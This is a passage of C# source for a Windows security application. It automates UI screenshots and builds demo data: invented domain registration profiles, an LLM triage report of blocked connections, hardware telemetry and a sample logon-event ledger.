                    win.SaveRenderedPng(Path.Combine(outDir, "67-v630-settings-granular-permissions-matrix.png"));

                    // Step 60 setup: v6.3.1 Organized Multi-Tier SSH + Upper Side-Branch Registry + Cascaded LAN Destinations Flow Map
                    win.SelectTab(5);
                    if (win.ForensicsSubTabButtons != null && win.ForensicsSubTabButtons.Length > 0 && win.ForensicsSubTabButtons[0] != null)
                    {
                        win.ForensicsSubTabButtons[0].RaiseEvent(new RoutedEventArgs(System.Windows.Controls.Primitives.ButtonBase.ClickEvent));
                    }
                    if (win.ForensicsWorkspace != null)
                    {
                        if (win.ForensicsWorkspace.IsRightDockVisible)
                        {
                            win.ForensicsWorkspace.ToggleRightDock();
                        }
                        win.ForensicsWorkspace.ApplyReport(BuildSampleSshRegistryFlowReport());
                    }
                }
                else if (step == 60)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "68-v631-forensics-organized-ssh-flow-map.png"));
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ConfigureShowcaseFirstInstallPreview();
                        win.MandatoryAuthOverlay.Visibility = Visibility.Visible;
                    }
                }
                else if (step == 61)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "69-v640-first-install-ec-recovery-key-setup.png"));
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ConfigureShowcaseLoginAndRecoveryPreview();
                        win.MandatoryAuthOverlay.Visibility = Visibility.Visible;
                    }
                }
                else if (step == 62)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "70-v640-mandatory-login-sso-and-recovery.png"));
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.ConfigureShowcaseEmergency120LetterLoaderPreview();
                        win.MandatoryAuthOverlay.Visibility = Visibility.Visible;
                    }
                }
                else if (step == 63)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "71-v641-emergency-120letter-key-loader.png"));
                    if (win.MandatoryAuthOverlay != null)
                    {
                        win.MandatoryAuthOverlay.Visibility = Visibility.Collapsed;
                    }
                    win.SelectTab(10); // Settings
                    if (win.SettingsWorkspace != null && win.SettingsWorkspace.SubscriptionAdminWorkspace != null)
                    {
                        win.SettingsWorkspace.SwitchSubPage(6);
                        win.SettingsWorkspace.SubscriptionAdminWorkspace.SelectSection(2);
                        if (win.SettingsWorkspace.SubscriptionAdminWorkspace.MfaEnrollmentCard != null)
                        {
                            win.SettingsWorkspace.SubscriptionAdminWorkspace.MfaEnrollmentCard.ConfigureShowcaseQrPreview();
                        }
                    }
                }
                else if (step == 64)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "72-v643-settings-authenticator-mfa-qrcode.png"));
                    win.SelectTab(14); // Dedicated Left-Sidebar Admin Page above Settings
                    if (win.AdminMainWorkspace != null)
                    {
                        win.AdminMainWorkspace.SelectSection(0);
                    }
                }
                else if (step == 65)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "73-v645-admin-sidebar-page.png"));
                    win.SelectTab(7); // Local Network (LAN) with Centralized Firewall Bar
                    win.SetLeftSidebarCollapsed(true); // Collapsible Left Sidebar in collapsed slim-rail state
                }
                else if (step == 66)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "74-v645-collapsed-left-sidebar-lan.png"));
                    win.SetLeftSidebarCollapsed(false);
                    win.SelectTab(14);
                    if (win.AdminMainWorkspace != null)
                    {
                        IpcResponse liveLogs = LocalIpcClient.TrySend(new IpcRequest
                        {
                            Command = "GET_SOFTWARE_LOGS",
                            Key = "winsecurepc-app.log",
                            Minutes = 200
                        }, 2500);
                        if (liveLogs != null && liveLogs.Ok && liveLogs.SoftwareLogsReport != null)
                        {
                            win.AdminMainWorkspace.ApplyLoggingGovernanceReport(liveLogs.SoftwareLogsReport);
                        }
                        win.AdminMainWorkspace.SelectSection(4);
                    }
                }
                else if (step == 67)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "75-v660-admin-logging-pqc-pfs-governance.png"));
                    win.Width = 1280;
                    win.Height = 820;
                    win.UpdateLayout();
                }
                else if (step == 68)
                {
                    win.SaveRenderedPng(Path.Combine(outDir, "76-v660-admin-logging-pqc-pfs-compact-1280.png"));
                    stepTimer.Stop();
                    win.ForceShutdownCleanly();
                }
            };
            stepTimer.Start();
        }

        private static DomainInfrastructureProfile BuildVerifyUiShowcaseInfraProfile(string cleanDomain, string cleanIp)
        {
            string dom = (cleanDomain ?? "").Trim().ToLowerInvariant();
            string ip = (cleanIp ?? "").Trim();
            if (ip.StartsWith("192.0.2.") || ip.StartsWith("192.168.") || ip.StartsWith("10.") || (string.IsNullOrEmpty(dom) && string.IsNullOrEmpty(ip)))
            {
                return new DomainInfrastructureProfile
                {
                    QueriedDomain = dom,
                    ObservedIp = ip,
                    IsPrivateOrLocal = true,
                    IsCompleteLiveLookup = true,
                    RegistrationSummary = "LAN / Private Subnet",
                    AuthoritativeDnsSummary = "Local LAN / Gateway DNS",
                    WebHostingSummary = !string.IsNullOrEmpty(ip) ? (ip + " [LAN]") : "Local LAN"
                };
            }

            string apex = DomainInfrastructureResolver.ExtractRegistrableApexDomain(dom);
            string registrar = "MarkMonitor, Inc.";
            string regOrg = "Enterprise Trust";
            string regCity = "Ashburn";
            string regState = "Virginia";
            string regCc = "US";
            string created = "2008-04-10";
            string expires = "2028-04-10";
            string nsHost = "dns1.p08.nsone.net";
            string nsIp = "198.51.44.8";
            string nsProv = "NS1 / IBM DNS";
            string nsCity = "New York, New York";
            string nsCc = "US";
            string hostOrg = "Cloudflare, Inc. (AS13335)";
            string hostCity = "Ashburn, Virginia";
            string hostCc = "US";
            bool isCdn = false;
            string cdnName = "";

            if (dom.Contains("cloudflare"))
            {
                registrar = "Cloudflare Registrar";
                regOrg = "Cloudflare, Inc.";
                regCity = "San Francisco";
                regState = "California";
                created = "2009-02-17";
                expires = "2030-02-17";
                nsHost = "ns3.cloudflare.com";
                nsIp = "162.159.0.33";
                nsProv = "Cloudflare DNS (AS13335)";
                nsCity = "San Francisco, California";
                hostCc = ip.StartsWith("104.18.") ? "CA" : "US";
                hostCity = hostCc == "CA" ? "Toronto, Ontario" : "San Francisco, California";
                isCdn = true;
                cdnName = "Cloudflare";
            }
            else if (dom.Contains("github"))
            {
                registrar = "MarkMonitor, Inc.";
                regOrg = "GitHub, Inc.";
                regCity = "San Francisco";
                regState = "California";
                created = "2007-10-09";
                expires = "2026-10-09";
                hostOrg = "GitHub, Inc. (AS36459)";
                hostCity = "San Francisco, California";
            }
            else if (dom.Contains("anthropic"))
            {
                registrar = "MarkMonitor, Inc.";
                regOrg = "Anthropic, PBC";
                regCity = "San Francisco";
                regState = "California";
                created = "2020-10-20";
                expires = "2027-10-20";
                nsHost = "ns-421.awsdns-52.com";
                nsIp = "205.251.193.165";
                nsProv = "Amazon Route 53";
                nsCity = "Seattle, Washington";
                hostOrg = "Anthropic, PBC (AS399358)";
                hostCity = "San Francisco, California";
            }
            else if (dom.Contains("microsoft"))
            {
                registrar = "MarkMonitor, Inc.";
                regOrg = "Microsoft Corp.";
                regCity = "Redmond";
                regState = "Washington";
                created = "2002-05-02";
                expires = "2027-05-02";
                nsHost = "ns1-39.azure-dns.com";
                nsIp = "13.107.236.39";
                nsProv = "Microsoft Azure DNS";
                nsCity = "Redmond, Washington";
                hostOrg = "Microsoft Corp. (AS8075)";
                hostCity = "Redmond, Washington";
                isCdn = true;
                cdnName = "Azure Front Door";
            }
            else if (dom.EndsWith(".ru") || dom.EndsWith(".cn") || ip.StartsWith("203.0.113."))
            {
                bool isCn = dom.EndsWith(".cn") || ip.StartsWith("223.");
                registrar = isCn ? "Alibaba Cloud Computing" : "RU-CENTER-RU";
                regOrg = "REDACTED FOR PRIVACY";
                regCity = "";
                regState = "";
                regCc = isCn ? "CN" : "RU";
                created = "2023-11-14";
                expires = "2026-11-14";
                nsHost = isCn ? "vip1.alidns.com" : "ns1.yandex.ru";
                nsIp = isCn ? "140.205.1.1" : "213.180.193.1";
                nsProv = isCn ? "Alibaba DNS" : "Yandex DNS";
                nsCity = isCn ? "Hangzhou, Zhejiang" : "Moscow, Moscow";
                nsCc = regCc;
                hostOrg = isCn ? "Aliyun Computing (AS37963)" : "Bulletproof Edge AS";
                hostCity = isCn ? "Hangzhou, Zhejiang" : "Moscow, Moscow";
                hostCc = regCc;
            }
            else if (dom.EndsWith(".de"))
            {
                registrar = "DENIC / Hetzner";
                regOrg = "EU Mirror Ops";
                regCity = "Frankfurt am Main";
                regState = "Hesse";
                regCc = "DE";
                nsHost = "ns1.your-server.de";
                nsIp = "213.133.100.98";
                nsProv = "Hetzner DNS (AS24940)";
                nsCity = "Falkenstein, Saxony";
                nsCc = "DE";
                hostOrg = "Fastly, Inc. (AS54113)";
                hostCity = "Frankfurt am Main, Hesse";
                hostCc = "DE";
                isCdn = true;
                cdnName = "Fastly";
            }

            string effIp = !string.IsNullOrEmpty(ip) ? ip : "198.51.100.84";
            DomainInfrastructureProfile prof = new DomainInfrastructureProfile
            {
                QueriedDomain = dom,
                RegistrableApexDomain = apex,
                ObservedIp = effIp,
                IsCompleteLiveLookup = true,
                ResolvedUtcIso = DateTime.UtcNow.ToString("o"),
                RegistrarName = registrar,
                RegistrantOrg = regOrg,
                RegistrantCity = regCity,
                RegistrantStateProvince = regState,
                RegistrantCountry = regCc,
                CreatedDate = created,
                ExpirationDate = expires,
                IsBehindReverseProxyOrCdn = isCdn,
                ReverseProxyOrCdnName = cdnName
            };
            if (!string.IsNullOrEmpty(apex))
            {
                prof.AuthoritativeNameservers.Add(new AuthoritativeNsEntry
                {
                    NameserverHost = nsHost,
                    ResolvedIpv4 = nsIp,
                    ProviderOrg = nsProv,
                    CountryCode = nsCc,
                    CountryName = nsCc,
                    CityOrRegion = nsCity
                });
            }
            prof.HostingRecords.Add(new WebHostingIpEntry
            {
                RecordType = "A",
                IpAddress = effIp,
                HostingOrg = hostOrg,
                CountryCode = hostCc,
                CountryName = hostCc,
                CityOrRegion = hostCity,
                IsReverseProxyOrCdn = isCdn,
                CdnProviderName = cdnName
            });
            DomainInfrastructureResolver.RefreshCompactSummaries(prof);
            return prof;
        }

        private static void AssertNonBlackFullDashboardCapture(byte[] pngBytes, int minWidth, int minHeight, string label)
        {
            if (pngBytes == null || pngBytes.Length < 8192)
            {
                throw new InvalidOperationException(label + " returned empty or truncated PNG bytes!");
            }
            using (MemoryStream ms = new MemoryStream(pngBytes))
            using (System.Drawing.Bitmap bmp = new System.Drawing.Bitmap(ms))
            {
                if (bmp.Width < minWidth || bmp.Height < minHeight)
                {
                    throw new InvalidOperationException(string.Format(
                        "{0} clipped to {1}x{2} instead of full dashboard >= {3}x{4}!",
                        label, bmp.Width, bmp.Height, minWidth, minHeight));
                }

                // Sample 4 quadrants (top-left, top-right, bottom-left, bottom-right) to prove the window was NOT
                // clipped to the ~680x42 top-left compact banner surrounded by pure black pixels!
                int[][] quadBounds = new int[][]
                {
                    new int[] { 20, bmp.Width / 2 - 20, 20, bmp.Height / 2 - 20 },
                    new int[] { bmp.Width / 2 + 20, bmp.Width - 20, 20, bmp.Height / 2 - 20 },
                    new int[] { 20, bmp.Width / 2 - 20, bmp.Height / 2 + 20, bmp.Height - 20 },
                    new int[] { bmp.Width / 2 + 20, bmp.Width - 20, bmp.Height / 2 + 20, bmp.Height - 20 }
                };

                for (int qi = 0; qi < quadBounds.Length; qi++)
                {
                    int x0 = quadBounds[qi][0];
                    int x1 = quadBounds[qi][1];
                    int y0 = quadBounds[qi][2];
                    int y1 = quadBounds[qi][3];
                    int nonBlackSamples = 0;
                    int stepX = Math.Max(8, (x1 - x0) / 18);
                    int stepY = Math.Max(8, (y1 - y0) / 14);
                    for (int y = y0; y < y1; y += stepY)
                    {
                        for (int x = x0; x < x1; x += stepX)
                        {
                            System.Drawing.Color c = bmp.GetPixel(x, y);
                            if (c.A > 0 && (c.R + c.G + c.B) >= 18)
                            {
                                nonBlackSamples++;
                            }
                        }
                    }
                    if (nonBlackSamples < 10)
                    {
                        throw new InvalidOperationException(string.Format(
                            "{0} failed pixel quadrant #{1} check ({2} non-black samples in {3}x{4} PNG — black clipping detected)!",
                            label, qi + 1, nonBlackSamples, bmp.Width, bmp.Height));
                    }
                }
            }
        }

        private static LlmOverviewReport BuildSampleLlmOverviewReport()
        {
            string nowIso = DateTime.UtcNow.ToString("o", System.Globalization.CultureInfo.InvariantCulture);
            LlmOverviewReport rep = new LlmOverviewReport
            {
                Settings = new LlmSettingsConfig
                {
                    ActivateLlm = true,
                    ConnectionType = "Embedded",
                    EmbeddedGgufModelPath = @"C:\WinSecurePC\data\models\Qwen3-8B-Q4_K_M.gguf",
                    EnableBlueTeamLogicGates = true,
                    LogicGateAutoContainHighConfidence = true,
                    LogicGateSmart8020EscalationOnly = true,
                    AutoIntervalMinutes = 5,
                    PreferredOperatingMode = "Auto"
                },
                Status = new LlmStatusSummaryInfo
                {
                    ActivateLlm = true,
                    OperatingMode = "Auto",
                    ProviderDisplay = "Sandboxed GGUF (Non-Admin Low-Integrity)",
                    ModelDisplay = "Qwen3-8B-Q4_K_M",
                    NextAutoSweepSeconds = 240,
                    LastSweepUtcIso = nowIso,
                    AutoIntervalMinutes = 5,
                    BlockedByLlmCount = 2
                },
                LogicGateReport = new LogicGateSweepReport
                {
                    DurationMs = 3.6,
                    ActorsEvaluated = 18,
                    FastPathCleanCount = 16,
                    EscalatedActorsCount = 2,
                    AutoContainedCount = 1,
                    OverallThreatLevel = "LOW"
                },
                ExecutiveSummary =
                    "DIRECTOR TRIAGE VERDICT [CLEAN CONTAINMENT ACTIVE]: Correlated 148 network flows, 18 running binaries, 5-Layer CPU Logic Gates (3.6 ms), and 612 sealed Windows Security/Sysmon/Defender events inside the CNSA 2.0 AES-256-GCM database.\r\n" +
                    "• Blocked 2 malvertising / RTB ad-exchange domains (malvert-track.example.ru, sync-pixel.adnet.example.cn) attempting cross-origin QUIC callouts.\r\n" +
                    "• Public-Port Outbound Tripwire blocked 1 unauthorized outbound TCP/22 probe to 203.0.113.88 (Private LAN SSH/RDP exempted & logged-only).\r\n" +
                    "• All 18 active Windows system & service binaries passed Microsoft .cat SHA-256 catalog verification and anti-clone Authenticode root pinning."
            };

            rep.Agents.Add(new LlmAgentStatusCard { AgentId = "director", AgentName = "1. Forensics Director", Specialty = "Logic Gates + Safety Gate", State = "Completed", ThreatLevel = "LOW", FindingsCount = 3, DurationMs = 385, LastUpdatedUtcIso = nowIso, SummaryText = "Synthesized 5-Layer CPU Logic Gates + 4 specialist sub-agents; 2 malvertising domains & 1 public port tripwire contained." });
            rep.Agents.Add(new LlmAgentStatusCard { AgentId = "sub_web", AgentName = "2. Web & External Traffic", Specialty = "TLS · DNS · Non-FVEY · QUIC", State = "Completed", ThreatLevel = "MEDIUM", FindingsCount = 2, DurationMs = 264, LastUpdatedUtcIso = nowIso, SummaryText = "Flagged & blocked 2 cross-origin malvertising domains; verified 7 FVEY TLS 1.3 / QUIC sessions." });
            rep.Agents.Add(new LlmAgentStatusCard { AgentId = "sub_proc", AgentName = "3. Services & Processes", Specialty = "SCM · Triggers · PID/PPID", State = "Completed", ThreatLevel = "CLEAN", FindingsCount = 0, DurationMs = 182, LastUpdatedUtcIso = nowIso, SummaryText = "Unmasked 14 shared svchost.exe service DLLs; zero unauthorized child shells or hollowing detected." });
            rep.Agents.Add(new LlmAgentStatusCard { AgentId = "sub_binary", AgentName = "4. Binary Hash & Signatures", Specialty = "MS .cat SHA-256 · Root · VT", State = "Completed", ThreatLevel = "CLEAN", FindingsCount = 1, DurationMs = 158, LastUpdatedUtcIso = nowIso, SummaryText = "17/18 binaries matched official Microsoft .cat SHA-256 catalogs; 1 unsigned updater contained." });
            rep.Agents.Add(new LlmAgentStatusCard { AgentId = "sub_lan", AgentName = "5. Local IP & Port Traffic", Specialty = "LAN Peers · Tripwires", State = "Alert", ThreatLevel = "HIGH", FindingsCount = 1, DurationMs = 132, LastUpdatedUtcIso = nowIso, SummaryText = "Contained outbound TCP/22 to public IP 203.0.113.88; RFC1918 LAN SSH/RDP permitted & audited." });

            rep.BinaryAudits.Add(new LlmBinaryVerificationRow { TimestampUtcIso = nowIso, ProcessName = "svchost.exe", Pid = 1420, ServiceName = "Dnscache", FilePath = @"C:\Windows\System32\svchost.exe", CatalogStatus = "VERIFIED (.cat SHA-256)", SignatureAndRootStatus = "Microsoft Windows Production PCA", LoadedModulesStatus = "28/28 Signed Modules", VirusTotalStatus = "0/72 Malicious", OverallVerdict = "VERIFIED OS BINARY" });
            rep.BinaryAudits.Add(new LlmBinaryVerificationRow { TimestampUtcIso = nowIso, ProcessName = "chrome.exe", Pid = 6100, ServiceName = "Browser", FilePath = @"C:\Program Files\Google\Chrome\Application\chrome.exe", CatalogStatus = "Third-Party Authenticode", SignatureAndRootStatus = "Signed · Google LLC", LoadedModulesStatus = "42/42 Signed Modules", VirusTotalStatus = "0/72 Malicious", OverallVerdict = "CLEAN SIGNED" });
            rep.BinaryAudits.Add(new LlmBinaryVerificationRow { TimestampUtcIso = nowIso, ProcessName = "updater-helper.exe", Pid = 11840, ServiceName = "", FilePath = @"C:\Users\Public\Downloads\updater-helper.exe", CatalogStatus = "NOT IN .CAT CATALOG", SignatureAndRootStatus = "UNSIGNED PE BINARY", LoadedModulesStatus = "1 Unsigned Module", VirusTotalStatus = "5/72 Suspicious", OverallVerdict = "SUSPICIOUS · BLOCKED" });

            rep.Decisions.Add(new LlmDecisionRecord { Id = "DEC-01", TimestampUtcIso = nowIso, SourceAgent = "Web & External Traffic", Decision = "BLOCKED", Category = "Web Traffic", Severity = "HIGH", ProcessName = "chrome.exe", Pid = 6100, TargetIp = "198.51.100.61", TargetDomain = "malvert-track.example.ru", TargetPort = 443, TargetDisplay = "malvert-track.example.ru (198.51.100.61:443)", ActionTaken = "WFP Domain + IP Blocked", EvidenceSummary = "Cross-origin RTB ad iframe redirect to high-risk TLD (.ru)" });
            rep.Decisions.Add(new LlmDecisionRecord { Id = "DEC-02", TimestampUtcIso = nowIso, SourceAgent = "Local IP & Port Traffic", Decision = "BLOCKED", Category = "Local IP / Port", Severity = "CRITICAL", ProcessName = "updater-helper.exe", Pid = 11840, TargetIp = "203.0.113.88", TargetDomain = "stage-relay.example.net", TargetPort = 22, TargetDisplay = "203.0.113.88:22 (TCP/SSH)", ActionTaken = "Public-Port 22 Tripwire Blocked", EvidenceSummary = "Unsigned binary attempted direct outbound TCP/22 to public IP" });
            return rep;
        }

        private static WarmachineBannerTelemetrySnapshot BuildSampleWarmachineBannerTelemetry()
        {
            long nowTs = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
            List<PowerHistoryPointDto> pwrSeries = new List<PowerHistoryPointDto>();
            List<double> spark = new List<double>();
            double[] wave = new double[] { 94, 98, 106, 142, 218, 246, 232, 168, 112, 104, 108, 195, 254, 240, 134, 106 };
            for (int i = 0; i < wave.Length; i++)
            {
                double w = wave[i];
                double gw = Math.Max(18, w - 52);
                spark.Add(w);
                pwrSeries.Add(new PowerHistoryPointDto
                {
                    TsUnix = nowTs - ((wave.Length - 1 - i) * 225),
                    AvgWatts = w,
                    MaxWatts = w + (w > 180 ? 28 : 9),
                    MinWatts = Math.Max(70, w - 12),
                    GpuWatts = gw,
                    SystemWatts = w - gw,
                    CpuPct = w > 180 ? 34.0 : 9.5,
                    GpuPct = w > 180 ? 88.0 : 6.0
                });
            }

            List<CpuLogicalCoreSampleDto> cores = new List<CpuLogicalCoreSampleDto>();
            for (int c = 0; c < 16; c++)
            {
                cores.Add(new CpuLogicalCoreSampleDto
                {
                    Id = c,
                    UtilPct = (c % 4 == 0) ? 18.4 : ((c % 3 == 0) ? 9.2 : 4.1),
                    Mhz = 4600
                });
            }

            return new WarmachineBannerTelemetrySnapshot
            {
                Engine = new LlmBannerEngineStatusDto
                {
                    State = "loaded",
                    BadgeLabel = "READY",
                    ModelShort = "Qwen3-8B-Q4_K_M (8K)",
                    IsCloudEgress = false,
                    IsSwappingOrActive = false
                },
                Context = new LlmBannerContextStatusDto
                {
                    UsedTokens = 1842,
                    MaxTokens = 8192,
                    UsedPct = 22.5,
                    LastPromptTokens = 1410,
                    LastCompletionTokens = 432,
                    IsProcessing = false,
                    EngineDisplay = "Qwen3-8B-Q4_K_M (Embedded · Auto)",
                    VaultStatusDisplay = "CNSA 2.0 Dual-PQC Sealed",
                    CompletedSweepsCount = 4
                },
                Cpu = new CpuTelemetryCardDto
                {
                    ModelName = "16-Core Workstation Processor",
                    Vendor = "GenuineIntel",
                    Architecture = "x64",
                    PopulatedSockets = 1,
                    PhysicalCores = 16,
                    LogicalThreads = 16,
                    TotalUtilPct = 11.4,
                    CurrentMhz = 4600,
                    MaxMhz = 5400,
                    PackageTempC = 48.5,
                    CachesSummary = "L2: 32.0 MiB · L3: 36.0 MiB",
                    FeaturesSummary = "x86-64, AVX2, NX/DEP, SLAT/VT-x, RDRAND",
                    SocketType = "Socket 0",
                    Cores = cores
                },
                Memory = new MemoryTelemetryCardDto
                {
                    InstalledBytes = 64L * 1024L * 1024L * 1024L,
                    InstalledIec = "64.0 GiB",
                    MaxCapacityBytes = 128L * 1024L * 1024L * 1024L,
                    MaxCapacityIec = "128.0 GiB",
                    MaxCapacityNote = "SMBIOS Motherboard Max Capacity",
                    CapacityInstalledPct = 50.0,
                    HeadroomIec = "64.0 GiB",
                    UsableBytes = 64L * 1024L * 1024L * 1024L,
                    UsableIec = "63.4 GiB",
                    UsedBytes = 15L * 1024L * 1024L * 1024L,
                    UsedIec = "15.2 GiB",
                    AvailBytes = 48L * 1024L * 1024L * 1024L,
                    AvailIec = "48.2 GiB",
                    UsedPct = 24.0,
                    UsedGb = 15.2,
                    TotalGb = 63.4,
                    SwapUsedIec = "0.4 GiB",
                    SwapTotalIec = "8.0 GiB",
                    SwapPct = 5.0,
                    SlotsPopulated = 2,
                    SlotsTotal = 2,
                    SlotsEmpty = 0,
                    MemType = "DDR5",
                    MemStyle = "SO-DIMM",
                    PrimaryModel = "DDR5-5600 Dual-Channel Kit",
                    SpeedMts = 5600,
                    RatedSpeedMts = 5600,
                    EccMode = "Non-ECC",
                    BoardModel = "Workstation System Board",
                    Modules = new List<DimmModuleCardDto>
                    {
                        new DimmModuleCardDto { Slot = "DIMM A1", Bank = "Channel A", SizeBytes = 32L * 1024L * 1024L * 1024L, SizeIec = "32.0 GiB", MemType = "DDR5", Style = "SO-DIMM · 64-bit", ModelLabel = "DDR5-5600 32GB Module", ConfiguredSpeedMts = 5600, RatedSpeedMts = 5600 },
                        new DimmModuleCardDto { Slot = "DIMM B1", Bank = "Channel B", SizeBytes = 32L * 1024L * 1024L * 1024L, SizeIec = "32.0 GiB", MemType = "DDR5", Style = "SO-DIMM · 64-bit", ModelLabel = "DDR5-5600 32GB Module", ConfiguredSpeedMts = 5600, RatedSpeedMts = 5600 }
                    }
                },
                Disk = new DiskTelemetryCardDto
                {
                    PrimaryUsedPct = 26.4,
                    DriveCount = 1,
                    RawTotalBytes = 2048L * 1024L * 1024L * 1024L,
                    RawTotalIec = "2.00 TiB",
                    RawTotalSi = "2.20 TB",
                    Volumes = new List<LogicalVolumeCardDto>
                    {
                        new LogicalVolumeCardDto { Mount = @"C:\", FsType = "NTFS", TotalIec = "2.00 TiB", UsedIec = "540.0 GiB", AvailIec = "1.47 TiB", UsedPct = 26.4 }
                    },
                    Drives = new List<PhysicalDriveCardDto>
                    {
                        new PhysicalDriveCardDto { DeviceName = "PhysicalDrive0", Model = "PCIe Gen4 NVMe Solid State Drive", MediaType = "NVMe SSD", State = "ONLINE", SizeIec = "2.00 TiB", SizeSi = "2.20 TB", PartitionCount = 3, RoleSummary = "3 partition(s)" }
                    }
                },
                Gpu = new GpuTelemetryCardDto
                {
                    Count = 1,
                    ModelLabel = "Dedicated Workstation GPU",
                    AvgUtilPct = 8.0,
                    VramPct = 27.2,
                    VramUsedGb = 6.5,
                    VramTotalGb = 24.0,
                    AvgTempC = 47.0,
                    TotalPowerWatts = 44.0,
                    TotalPowerLimitWatts = 175.0,
                    Devices = new List<GpuDeviceCardDto>
                    {
                        new GpuDeviceCardDto { Id = 0, Name = "GPU 0 (Dedicated GPU 24GB)", FullName = "Dedicated Workstation GPU", UtilPct = 8.0, VramUsedMb = 6656, VramTotalMb = 24576, VramPct = 27.1, TempC = 47.0, PowerWatts = 44.0, PowerLimitWatts = 175.0, DriverVersion = "572.60", IsDiscrete = true }
                    }
                },
                ThermalTempC = 47.0,
                ThermalSensorSource = "GPU Die Thermal Sensor",
                Power = new PowerTelemetryReportDto
                {
                    CurrentWatts = 106.0,
                    GpuWatts = 44.0,
                    SystemWatts = 62.0,
                    PsuCapacityWatts = 330,
                    PsuSource = "auto",
                    PsuPct = 32.1,
                    MeterSource = "Measured GPU SMI + CPU Package Load",
                    RangeKey = "1h",
                    IsZoomed = false,
                    BucketSeconds = 225,
                    AvgWatts = 160.2,
                    PeakWatts = 282.0,
                    MinWatts = 82.0,
                    DeltaVsAvgWatts = -54.2,
                    EnergyKwh = 0.160,
                    PeakPsuPct = 85.5,
                    SampleCount = 240,
                    SparklineWatts = spark,
                    Series = pwrSeries
                }
            };
        }

        private static AccessTopologyReport BuildSampleAccessTopologyReport()
        {
            DateTime nowLocal = DateTime.Today.AddHours(14).AddMinutes(25);
            List<AccessLedgerEventRow> hist = new List<AccessLedgerEventRow>();
            string[] sampleHours = new string[] { "09:12:04", "10:40:18", "11:15:52", "13:05:33", "14:18:10" };

            for (int d = 6; d >= 0; d--)
            {
                string day = DateTime.Today.AddDays(-d).ToString("yyyy-MM-dd");
                DateTime dayUtc = DateTime.Parse(day + " 11:15:00").ToUniversalTime();

                hist.Add(new AccessLedgerEventRow
                {
                    RecordKey = "DEMO:CON:" + d,
                    TimestampUtcIso = dayUtc.ToString("o"),
                    TimestampLocal = day + " " + sampleHours[d % sampleHours.Length],
                    VectorKind = "Console",
                    EventCodeDisplay = "4624 (Type 2)",
                    SourceIp = "Physical / KVM Console",
                    Hostname = "SECOPS-WORKSTATION",
                    AccountDisplay = "CORP\\secops-admin",
                    PrivilegeDisplay = "Interactive Workstation Token",
                    StatusBadge = "AUTHENTICATED",
                    Detail = "Local console interactive logon",
                    CallerPid = 864,
                    CallerProcessName = "winlogon.exe",
                    CallerProcessPath = @"C:\Windows\System32\winlogon.exe",
                    AssociatedService = "Windows Logon User Interface Host"
                });

                if (d % 2 == 0)
                {
                    hist.Add(new AccessLedgerEventRow
                    {
                        RecordKey = "DEMO:SSH:" + d,
                        TimestampUtcIso = dayUtc.AddMinutes(25).ToString("o"),
                        TimestampLocal = day + " 12:20:15",
                        VectorKind = "SSH",
                        EventCodeDisplay = "OpenSSH (publickey)",
                        SourceIp = "198.51.100.24",
                        Hostname = "bastion-01.corp.example",
                        AccountDisplay = "CORP\\netops-oncall",
                        PrivilegeDisplay = "SSH Shell (ed25519)",
                        StatusBadge = "SSH AUTH",
                        Detail = "OpenSSH publickey session from jump bastion",
                        CallerPid = 3412,
                        CallerProcessName = "sshd.exe",
                        CallerProcessPath = @"C:\Windows\System32\OpenSSH\sshd.exe",
                        AssociatedService = "sshd (OpenSSH SSH Server)"
                    });
                }

                if (d <= 3)
                {
                    hist.Add(new AccessLedgerEventRow
                    {
                        RecordKey = "DEMO:RDP:" + d,
                        TimestampUtcIso = dayUtc.AddMinutes(42).ToString("o"),
                        TimestampLocal = day + " 13:45:09",
                        VectorKind = "RDP",
                        EventCodeDisplay = "4624 (Type 10)",
                        SourceIp = "192.0.2.15",
                        Hostname = "admin-ws.corp.example",
                        AccountDisplay = "CORP\\secops-admin",
                        PrivilegeDisplay = "RemoteInteractive Session",
                        StatusBadge = "AUTHENTICATED",
                        Detail = "RDP Shortpath TLS + UDP/3389 management session",
                        CallerPid = 1924,
                        CallerProcessName = "svchost.exe",
                        CallerProcessPath = @"C:\Windows\System32\svchost.exe",
                        AssociatedService = "TermService (Remote Desktop Services)"
                    });
                }

                if (d == 4 || d == 1 || d == 0)
                {
                    hist.Add(new AccessLedgerEventRow
                    {
                        RecordKey = "DEMO:ELEV:" + d,
                        TimestampUtcIso = dayUtc.AddMinutes(55).ToString("o"),
                        TimestampLocal = day + " 14:05:22",
                        VectorKind = "Elevation",
                        EventCodeDisplay = "4672 (Admin)",
                        SourceIp = "192.0.2.15",
                        Hostname = "SECOPS-WORKSTATION",
                        AccountDisplay = "CORP\\secops-admin",
                        PrivilegeDisplay = "UAC Admin Split-Token (4672)",
                        StatusBadge = "ADMIN TOKEN",
                        Detail = "Special Administrator privileges assigned",
                        CallerPid = 748,
                        CallerProcessName = "lsass.exe",
                        CallerProcessPath = @"C:\Windows\System32\lsass.exe",
                        AssociatedService = "SamSs / LSA Security Subsystem"
                    });
                }

                if (d == 2 || d == 0)
                {
                    hist.Add(new AccessLedgerEventRow
                    {
                        RecordKey = "DEMO:FAIL:" + d,
                        TimestampUtcIso = dayUtc.AddMinutes(65).ToString("o"),
                        TimestampLocal = day + " 14:19:47",
                        VectorKind = "Failed",
                        EventCodeDisplay = "4625 (Type 10)",
                        SourceIp = "203.0.113.77",
                        Hostname = "untrusted-probe.example",
                        AccountDisplay = "Administrator",
                        PrivilegeDisplay = "DENIED — 0xC000006A (Bad Password)",
                        StatusBadge = "FAILED AUTH",
                        Detail = "Pre-auth credential probe rejected",
                        CallerPid = 1924,
                        CallerProcessName = "svchost.exe",
                        CallerProcessPath = @"C:\Windows\System32\svchost.exe",
                        AssociatedService = "TermService (Remote Desktop Services)",
                        FailureReason = "0xC000006A (Bad Password)"
                    });
                }
            }

            hist.Add(new AccessLedgerEventRow
            {
                RecordKey = "DEMO:RUNAS:0",
